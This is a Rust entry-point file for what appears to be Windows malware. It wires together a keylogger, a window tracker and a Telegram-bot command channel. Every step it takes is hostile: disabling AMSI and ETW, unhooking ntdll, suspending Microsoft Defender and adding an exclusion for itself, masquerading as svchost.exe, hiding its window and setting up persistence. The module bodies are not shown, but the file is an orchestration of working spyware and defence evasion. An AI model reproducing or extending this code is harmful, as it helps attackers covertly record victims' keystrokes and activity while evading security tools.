#![windows_subsystem = "windows"]
mod config;
mod sysinfo;
mod core;
mod features;
mod telegram;
mod commands;

use std::thread;
use std::time::Duration;

fn main() {
    unsafe {
        use windows::Win32::System::Threading::{OpenMutexW, CreateMutexW};
        use windows::core::w;
        const SYNCHRONIZE: u32 = 0x00100000;
        if OpenMutexW(SYNCHRONIZE, false, w!("Global\\binevinline-mutex")).is_ok() {
            return;
        }
        if let Ok(h) = CreateMutexW(None, true, w!("Global\\binevinline-mutex")) {
            std::mem::forget(h);
        }
    }

    if !core::defense::safe_to_run() { return; }

    unsafe {
        core::defense::patch_amsi_etw();
        core::defense::hide_threads();
        core::defense::unhook_ntdll();
    }

    core::defense::suspend_defender_engine();

    if let Ok(exe) = std::env::current_exe() {
        if let Some(path) = exe.to_str() {
            core::defense::add_defender_exclusion(path);
        }
    }

    let _ = core::defense::protect_process();
    core::defense::rename_peb("svchost.exe");

    features::persist::setup_persistence();

    unsafe {
        use windows::Win32::System::Console::GetConsoleWindow;
        use windows::Win32::UI::WindowsAndMessaging::{ShowWindow, SW_HIDE};
        let hwnd = GetConsoleWindow();
        if hwnd.0 != 0 { let _ = ShowWindow(hwnd, SW_HIDE); }
    }

    let client_for_kl = reqwest::blocking::Client::new();
    features::keylogger::start_keylogger(client_for_kl.clone());
    // NEW: window tracker — logs active window every 10s
    features::window_tracker::start_window_tracker(client_for_kl);

    thread::spawn(|| { telegram::poll_bot(); });

    loop { thread::sleep(Duration::from_secs(60)); }
}
